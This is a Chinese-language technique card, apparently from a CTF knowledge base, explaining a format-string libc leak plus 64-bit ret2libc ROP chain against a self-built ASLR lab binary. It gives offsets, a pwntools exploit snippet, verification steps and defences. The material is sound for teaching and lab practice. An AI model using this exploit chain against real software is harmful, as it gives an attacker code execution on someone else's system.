---
schema_version: 1
technique_id: "pwn/aslr-format-leak-ret2libc-amd64"
name: "ASLR 开启下的格式串 libc 泄漏 + 64 位 ret2libc"
category: pwn
subcategory: "aslr/format-string-leak"
status: draft
confidence: medium
prerequisites:
  - "公开授权靶场或自建教学靶场；可本地运行目标进程"
  - "存在可用的指针泄漏（格式串 %p 等）以及栈溢出等写入控制流的机会"
  - "无 canary/NX 可执行或可用 ROP；本机 libc 被 pwntools 识别"
tools: ["pwntools", "gcc", "objdump", "gdb"]
verified_on: "2026-12-22"
last_reviewed: ""
source_sessions:
  - "20261222-selflab-pwn-aslr-leak-ret2libc"
references: []
tags: [pwn, aslr, format-string, leak, ret2libc, amd64, synthetic]
---

# 技巧：ASLR 开启下的格式串 libc 泄漏 + 64 位 ret2libc

## 1. 一句话说明

ASLR 开启时直接写死 libc 地址会失败。先用格式串 `%N$p` 泄漏栈上的 libc 返回地址（通过本地诊断确定其相对 libc base 的固定偏移），计算 libc base 后用 `system` + `pop rdi; ret` 构造 ROP，在栈溢出时调用 `system(CMD)` 完成利用。

## 2. 适用与失效条件

| 维度 | 内容 |
|---|---|
| 适用信号 | 存在格式串泄漏（或任意读）可拿到 libc 指针；存在栈溢出/写控制流；无 canary；ASLR 开启但偏移固定 |
| 前提 | 公开授权/自建靶场；能本地多次运行并检查 `/proc/<pid>/maps` 仅用于**离线确定泄漏偏移**；最终利用只依赖泄漏值 |
| 失效/不适用 | 没有泄漏点、输出受限无法读到泄漏、PIE+栈地址也需泄漏而无法获得、Full RELRO（仅影响 GOT 路线，ret2libc 仍可但需栈地址）、CET/Shadow Stack 阻止 ROP |
| 常见误判 | pwntools 未设置 `context.arch='amd64'` 导致 `ROP` 打包报错；忘记栈 16 字节对齐需加一个 `ret` gadget；误把某次泄漏值当固定地址（应保存的是相对 libc base 的偏移） |

## 3. 侦察与确认

1. `checksec`/`readelf` 确认 PIE/Canary/NX/RELRO 与 ASLR（`cat /proc/sys/kernel/randomize_va_space`）；
2. 反汇编确认缓冲区与返回地址偏移（如 buf 在 rbp-0x80 → saved ret 偏移 0x88）；
3. 用 pwntools 发送 `%1$p..%30$p` 扫描泄漏；用 `/proc/<pid>/maps` 找到 libc base 计算每个候选值的相对偏移，选择跨多次运行稳定的索引（本例 `%23$p` → libc+0x2a1ca）；
4. 用 `ELF('/lib/x86_64-linux-gnu/libc.so.6')` 取 `system` 与 ROP gadgets（`pop rdi; ret`、`ret`）。

## 4. 步骤（最小可复现）

1. 新建进程，读提示后发送 `%23$p`，解析泄漏值 `leak`；
2. `libc_base = leak - 0x2a1ca`；`system = libc_base + libc.symbols['system']`；
3. 构造 `payload = b"A"*0x88 + p64(ret) + p64(pop_rdi) + p64(CMD_ADDR) + p64(system)`；
4. 发送 payload，读取输出并计算 flag SHA-256 比对预期。

```python
context.arch = "amd64"
p = process("./aslr_lab"); p.sendline(b"%23$p"); leak = parse(p.recvuntil(b"pay> "))
libc_base = leak - 0x2a1ca
libc.address = libc_base
rop = ROP(libc)
payload = b"A"*0x88 + p64(rop.find_gadget(["ret"]).address) + \
          p64(rop.find_gadget(["pop rdi","ret"]).address) + p64(cmd_addr) + p64(libc.symbols["system"])
```

## 5. 验证方法

- 成功：输出合成 flag（本 lab `flag_sha256=905a5459...`，`matches_expected=True`），每次运行泄漏不同但算出的 libc base 正确。
- 失败典型：泄漏偏移选错（地址不在 libc 页范围）、未设置 64 位 context 导致打包异常、栈未对齐导致 `system` 内部 movaps 崩溃。
- 证据强度：**synthetic 自建靶场**单例验证（D3，自检）；不是真实赛题战绩。

## 6. 变体与边界

- 变体：`%s` 读取 GOT 泄漏 libc；用 `send`/`recv` 网络服务；PIE 时先泄漏代码段指针；无 `pop rdi` 时用 `__libc_csu_init` 或 SROP。
- 防护：ASLR + PIE + Full RELRO + canary + CET/Shadow Stack；
- 合规：仅用于公开授权/自建教学靶场。

## 7. 证据

- `verified_on`：2026-12-22
- 来源会话：`20261222-selflab-pwn-aslr-leak-ret2libc`
- 关键数据：`%23$p` leak offset `0x2a1ca`；运行示例 `leak=0x75f90e02a1ca`、`libc_base=0x75f90e000000`；`flag_sha256=905a54590d76e22be040fb0592e50a0d5c968bf7e49f06a65b027717663999cc`；`matches_expected=True`。
- 本地二进制：`memory/data/raw/train/pwn/selflab-aslr-leak-ret2libc/aslr_lab`（gitignored）。

## 8. 相关条目与变更记录

- 相关经验：`EXP-20261222-selflab-aslr-leak-ret2libc`
- 相关技巧：`pwn/setuid-network-format-string-hhn-got-system`
- 变更：2026-12-22 初稿（lead，synthetic lab）
